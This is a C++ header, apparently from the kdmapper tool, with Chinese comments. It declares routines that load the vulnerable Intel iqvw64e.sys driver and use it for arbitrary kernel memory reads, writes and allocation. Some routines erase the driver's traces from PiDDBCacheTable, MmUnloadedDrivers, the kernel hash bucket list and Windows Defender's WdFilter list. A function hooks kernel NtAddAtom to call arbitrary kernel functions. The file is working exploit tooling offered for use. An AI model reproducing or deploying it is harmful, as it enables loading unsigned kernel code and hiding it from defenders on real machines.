#pragma once
#include <Windows.h>
#include <string>
#include <iostream>

#include "utils.hpp"
#include "nt.hpp"

/**
 * @brief Intel漏洞驱动操作命名空间
 * 
 * 提供对Intel网络适配器漏洞驱动(iqvw64e.sys)的加载、卸载和内核操作功能
 * 该驱动被利用来执行内核级别的内存读写操作
 */
namespace intel_driver
{
	/**
	 * @brief IOCTL控制码
	 * 
	 * 用于与漏洞驱动通信的I/O控制码
	 */
	constexpr ULONG32 ioctl1 = 0x80862007;

	/**
	 * @brief 清理PiDDB缓存表
	 * 
	 * 从内核的PiDDBCacheTable中删除驱动记录，消除驱动加载痕迹
	 * 
	 * @param device_handle 设备句柄
	 * @return true 清理成功
	 * @return false 清理失败
	 */
	bool ClearPiDDBCacheTable(HANDLE device_handle);

	/**
	 * @brief 清理内核哈希桶列表
	 * 
	 * 从内核的g_KernelHashBucketList中删除驱动记录，消除驱动签名验证痕迹
	 * 
	 * @param device_handle 设备句柄
	 * @return true 清理成功
	 * @return false 清理失败
	 */
	bool ClearKernelHashBucketList(HANDLE device_handle);

	/**
	 * @brief 清理已卸载驱动列表
	 * 
	 * 从内核的MmUnloadedDrivers中删除驱动记录，消除驱动卸载痕迹
	 * 
	 * @param device_handle 设备句柄
	 * @return true 清理成功
	 * @return false 清理失败
	 */
	bool ClearMmUnloadedDrivers(HANDLE device_handle);

	/**
	 * @brief 清理WdFilter驱动列表
	 * 
	 * 从Windows Defender过滤驱动列表中删除记录
	 * 
	 * @param device_handle 设备句柄
	 * @return true 清理成功
	 * @return false 清理失败
	 */
	bool ClearWdFilterDriverList(HANDLE device_handle);

	/**
	 * @brief 检查驱动是否正在运行
	 * 
	 * 检查漏洞驱动是否已经被加载
	 * 
	 * @return true 驱动已加载
	 * @return false 驱动未加载
	 */
	bool IsRunning();

	/**
	 * @brief 加载漏洞驱动
	 * 
	 * 执行完整的驱动加载流程：
	 * 1. 生成随机驱动名称
	 * 2. 从内存释放驱动文件
	 * 3. 注册并启动服务
	 * 4. 打开设备句柄
	 * 
	 * @return HANDLE 设备句柄，失败返回INVALID_HANDLE_VALUE
	 */
	HANDLE Load();

	/**
	 * @brief 卸载漏洞驱动
	 * 
	 * 执行完整的驱动卸载流程：
	 * 1. 关闭设备句柄
	 * 2. 停止并删除服务
	 * 3. 销毁驱动文件数据
	 * 4. 删除驱动文件
	 * 
	 * @param device_handle 设备句柄
	 * @return true 卸载成功
	 * @return false 卸载失败
	 */
	bool Unload(HANDLE device_handle);

	/**
	 * @brief 内核内存复制
	 * 
	 * 在内核内存空间中复制数据
	 * 
	 * @param device_handle 设备句柄
	 * @param destination 目标地址(内核地址)
	 * @param source 源地址
	 * @param size 复制大小
	 * @return true 复制成功
	 * @return false 复制失败
	 */
	bool MemCopy(HANDLE device_handle, uint64_t destination, uint64_t source, uint64_t size);

	/**
	 * @brief 内核内存填充
	 * 
	 * 用指定值填充内核内存区域
	 * 
	 * @param device_handle 设备句柄
	 * @param address 目标地址(内核地址)
	 * @param value 填充值
	 * @param size 填充大小
	 * @return true 填充成功
	 * @return false 填充失败
	 */
	bool SetMemory(HANDLE device_handle, uint64_t address, uint32_t value, uint64_t size);

	/**
	 * @brief 获取物理地址
	 * 
	 * 将虚拟地址转换为物理地址
	 * 
	 * @param device_handle 设备句柄
	 * @param address 虚拟地址
	 * @param out_physical_address 输出参数，物理地址
	 * @return true 转换成功
	 * @return false 转换失败
	 */
	bool GetPhysicalAddress(HANDLE device_handle, uint64_t address, uint64_t* out_physical_address);

	/**
	 * @brief 映射IO空间
	 * 
	 * 将物理内存映射到虚拟地址空间
	 * 
	 * @param device_handle 设备句柄
	 * @param physical_address 物理地址
	 * @param size 映射大小
	 * @return uint64_t 映射后的虚拟地址。失败返回0
	 */
	uint64_t MapIoSpace(HANDLE device_handle, uint64_t physical_address, uint32_t size);

	/**
	 * @brief 取消IO空间映射
	 * 
	 * 取消之前的IO空间映射
	 * 
	 * @param device_handle 设备句柄
	 * @param address 虚拟地址
	 * @param size 映射大小
	 * @return true 取消成功
	 * @return false 取消失败
	 */
	bool UnmapIoSpace(HANDLE device_handle, uint64_t address, uint32_t size);

	/**
	 * @brief 读取内核内存
	 * 
	 * 从内核地址空间读取数据到用户缓冲区
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @param buffer 输出缓冲区
	 * @param size 读取大小
	 * @return true 读取成功
	 * @return false 读取失败
	 */
	bool ReadMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size);

	/**
	 * @brief 写入内核内存
	 * 
	 * 将用户缓冲区数据写入内核地址空间
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @param buffer 输入缓冲区
	 * @param size 写入大小
	 * @return true 写入成功
	 * @return false 写入失败
	 */
	bool WriteMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size);

	/**
	 * @brief 写入只读内存
	 * 
	 * 绕过写保护向只读内核内存写入数据
	 * 通过物理地址映射实现
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @param buffer 输入缓冲区
	 * @param size 写入大小
	 * @return true 写入成功
	 * @return false 写入失败
	 */
	bool WriteToReadOnlyMemory(HANDLE device_handle, uint64_t address, void* buffer, uint32_t size);

	/**
	 * @brief 分配独立页面内存
	 * 
	 * 在内核中分配具有独立页面的可执行内存
	 * 
	 * @param device_handle 设备句柄
	 * @param size 分配大小
	 * @return uint64_t 分配的内核地址。失败返回0
	 */
	uint64_t MmAllocateIndependentPagesEx(HANDLE device_handle, uint32_t size);

	/**
	 * @brief 释放独立页面内存
	 * 
	 * 释放之前分配的独立页面内存
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @param size 释放大小
	 * @return true 释放成功
	 * @return false 释放失败
	 */
	bool MmFreeIndependentPages(HANDLE device_handle, uint64_t address, uint32_t size);

	/**
	 * @brief 设置页面保护属性
	 * 
	 * 修改内核内存页面的保护属性
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @param size 内存大小
	 * @param new_protect 新的保护属性
	 * @return BOOLEAN 设置结果
	 */
	BOOLEAN MmSetPageProtection(HANDLE device_handle, uint64_t address, uint32_t size, ULONG new_protect);

	/**
	 * @brief 分配内核内存池
	 * 
	 * 从内核池分配内存
	 * 
	 * @param device_handle 设备句柄
	 * @param pool_type 池类型
	 * @param size 分配大小
	 * @return uint64_t 分配的内核地址。失败返回0
	 */
	uint64_t AllocatePool(HANDLE device_handle, nt::POOL_TYPE pool_type, uint64_t size);

	/**
	 * @brief 释放内核内存池
	 * 
	 * 释放之前分配的内核内存
	 * 
	 * @param device_handle 设备句柄
	 * @param address 内核地址
	 * @return true 释放成功
	 * @return false 释放失败
	 */
	bool FreePool(HANDLE device_handle, uint64_t address);

	/**
	 * @brief 获取内核模块导出函数地址
	 * 
	 * 解析内核模块的导出表获取函数地址
	 * 
	 * @param device_handle 设备句柄
	 * @param kernel_module_base 模块基地址
	 * @param function_name 函数名称
	 * @return uint64_t 函数地址。失败返回0
	 */
	uint64_t GetKernelModuleExport(HANDLE device_handle, uint64_t kernel_module_base, const std::string& function_name);

	/**
	 * @brief 解析相对地址
	 * 
	 * 从指令中解析RIP相对地址
	 * 
	 * @param Instruction 指令地址
	 * @param OffsetOffset 偏移量在指令中的位置
	 * @param InstructionSize 指令大小
	 * @return PVOID 解析后的绝对地址
	 */
	PVOID ResolveRelativeAddress(_In_ PVOID Instruction, _In_ ULONG OffsetOffset, _In_ ULONG InstructionSize);

	/**
	 * @brief 在内核中搜索特征码
	 * 
	 * 在指定内核内存范围内搜索特征码模式
	 * 
	 * @param device_handle 设备句柄
	 * @param dwAddress 搜索起始地址
	 * @param dwLen 搜索范围大小
	 * @param bMask 特征码字节序列
	 * @param szMask 掩码字符串('x'=匹配,'?'=忽略)
	 * @return uintptr_t 找到的地址。未找到返回0
	 */
	uintptr_t FindPatternAtKernel(HANDLE device_handle, uintptr_t dwAddress, uintptr_t dwLen, BYTE* bMask, const char* szMask);

	/**
	 * @brief 在内核中查找节区
	 * 
	 * 在内核模块中查找指定名称的节区
	 * 
	 * @param device_handle 设备句柄
	 * @param sectionName 节区名称
	 * @param modulePtr 模块基地址
	 * @param size 输出参数，节区大小
	 * @return uintptr_t 节区地址。未找到返回0
	 */
	uintptr_t FindSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, PULONG size);

	/**
	 * @brief 在内核节区中搜索特征码
	 * 
	 * 在指定内核模块节区中搜索特征码模式
	 * 
	 * @param device_handle 设备句柄
	 * @param sectionName 节区名称
	 * @param modulePtr 模块基地址
	 * @param bMask 特征码字节序列
	 * @param szMask 掩码字符串
	 * @return uintptr_t 找到的地址。未找到返回0
	 */
	uintptr_t FindPatternInSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, BYTE* bMask, const char* szMask);

	/**
	 * @brief 独占获取资源锁
	 * 
	 * 调用内核的ExAcquireResourceExclusiveLite函数
	 * 
	 * @param device_handle 设备句柄
	 * @param Resource 资源指针
	 * @param wait 是否等待
	 * @return true 获取成功
	 * @return false 获取失败
	 */
	bool ExAcquireResourceExclusiveLite(HANDLE device_handle, PVOID Resource, BOOLEAN wait);

	/**
	 * @brief 释放资源锁
	 * 
	 * 调用内核的ExReleaseResourceLite函数
	 * 
	 * @param device_handle 设备句柄
	 * @param Resource 资源指针
	 * @return true 释放成功
	 * @return false 释放失败
	 */
	bool ExReleaseResourceLite(HANDLE device_handle, PVOID Resource);

	/**
	 * @brief 从AVL表中删除元素
	 * 
	 * 调用内核的RtlDeleteElementGenericTableAvl函数
	 * 
	 * @param device_handle 设备句柄
	 * @param Table AVL表指针
	 * @param Buffer 要删除的元素
	 * @return BOOLEAN 删除结果
	 */
	BOOLEAN RtlDeleteElementGenericTableAvl(HANDLE device_handle, PVOID Table, PVOID Buffer);

	/**
	 * @brief 在AVL表中查找元素
	 * 
	 * 调用内核的RtlLookupElementGenericTableAvl函数
	 * 
	 * @param device_handle 设备句柄
	 * @param Table AVL表指针
	 * @param Buffer 查找键值
	 * @return PVOID 找到的元素指针。未找到返回nullptr
	 */
	PVOID RtlLookupElementGenericTableAvl(HANDLE device_handle, nt::PRTL_AVL_TABLE Table, PVOID Buffer);

	/**
	 * @brief 在PiDDB缓存表中查找条目
	 * 
	 * 根据时间戳和驱动名在PiDDBCacheTable中查找条目
	 * 
	 * @param device_handle 设备句柄
	 * @param PiDDBCacheTable 缓存表指针
	 * @param timestamp 驱动时间戳
	 * @param name 驱动名称
	 * @return PiDDBCacheEntry* 找到的条目指针。未找到返回nullptr
	 */
	nt::PiDDBCacheEntry* LookupEntry(HANDLE device_handle, nt::PRTL_AVL_TABLE PiDDBCacheTable, ULONG timestamp, const wchar_t* name);

	/**
	 * @brief 获取驱动名称
	 * 
	 * 获取随机生成的驱动服务名称
	 * 
	 * @return std::wstring 驱动名称
	 */
	std::wstring GetDriverNameW();

	/**
	 * @brief 获取驱动路径
	 * 
	 * 获取驱动文件的完整路径(在临时目录中)
	 * 
	 * @return std::wstring 驱动文件路径
	 */
	std::wstring GetDriverPath();

	/**
	 * @brief 获取调试特权
	 * 
	 * 启用当前进程的SeDebugPrivilege特权
	 * 
	 * @return NTSTATUS 操作状态
	 */
	NTSTATUS AcquireDebugPrivilege();

	/**
	 * @brief 调用内核函数
	 * 
	 * 通过Hook NtAddAtom实现内核函数调用
	 * 最多支持4个参数
	 * 
	 * @tparam T 返回值类型
	 * @tparam A 参数类型包
	 * @param device_handle 设备句柄
	 * @param out_result 输出参数，函数返回值
	 * @param kernel_function_address 内核函数地址
	 * @param arguments 函数参数
	 * @return true 调用成功
	 * @return false 调用失败
	 */
	template<typename T, typename ...A>
	bool CallKernelFunction(HANDLE device_handle, T* out_result, uint64_t kernel_function_address, const A ...arguments) {
		constexpr auto call_void = std::is_same_v<T, void>;

		static_assert(sizeof...(A) <= 4, "CallKernelFunction: 参数过多，最多支持4个参数");

		if constexpr (!call_void) {
			if (!out_result)
				return false;
		}
		else {
			UNREFERENCED_PARAMETER(out_result);
		}

		if (!kernel_function_address)
			return false;

		HMODULE ntdll = GetModuleHandleA("ntdll.dll");
		if (ntdll == 0) {
			kdmLog(L"[-] 加载ntdll.dll失败" << std::endl);
			return false;
		}

		const auto NtAddAtom = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtAddAtom"));
		if (!NtAddAtom) {
			kdmLog(L"[-] 获取ntdll.NtAddAtom导出失败" << std::endl);
			return false;
		}

		uint8_t kernel_injected_jmp[] = { 0x48, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xff, 0xe0 };
		uint8_t original_kernel_function[sizeof(kernel_injected_jmp)];
		*(uint64_t*)&kernel_injected_jmp[2] = kernel_function_address;

		static uint64_t kernel_NtAddAtom = 0;
		if (!kernel_NtAddAtom) {
			kernel_NtAddAtom = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "NtAddAtom");
		}
		
		if (!kernel_NtAddAtom) {
			kdmLog(L"[-] 获取ntoskrnl.NtAddAtom导出失败" << std::endl);
			return false;
		}

		if (!ReadMemory(device_handle, kernel_NtAddAtom, &original_kernel_function, sizeof(kernel_injected_jmp)))
			return false;

		if (original_kernel_function[0] == kernel_injected_jmp[0] &&
			original_kernel_function[1] == kernel_injected_jmp[1] &&
			original_kernel_function[sizeof(kernel_injected_jmp) - 2] == kernel_injected_jmp[sizeof(kernel_injected_jmp) - 2] &&
			original_kernel_function[sizeof(kernel_injected_jmp) - 1] == kernel_injected_jmp[sizeof(kernel_injected_jmp) - 1]) {
			kdmLog(L"[-] 失败：代码已被Hook！可能存在其他kdmapper实例" << std::endl);
			return false;
		}

		if (!WriteToReadOnlyMemory(device_handle, kernel_NtAddAtom, &kernel_injected_jmp, sizeof(kernel_injected_jmp)))
			return false;

		if constexpr (!call_void) {
			using FunctionFn = T(__stdcall*)(A...);
			const auto Function = reinterpret_cast<FunctionFn>(NtAddAtom);
			*out_result = Function(arguments...);
		}
		else {
			using FunctionFn = void(__stdcall*)(A...);
			const auto Function = reinterpret_cast<FunctionFn>(NtAddAtom);
			Function(arguments...);
		}

		return WriteToReadOnlyMemory(device_handle, kernel_NtAddAtom, original_kernel_function, sizeof(kernel_injected_jmp));
	}
}
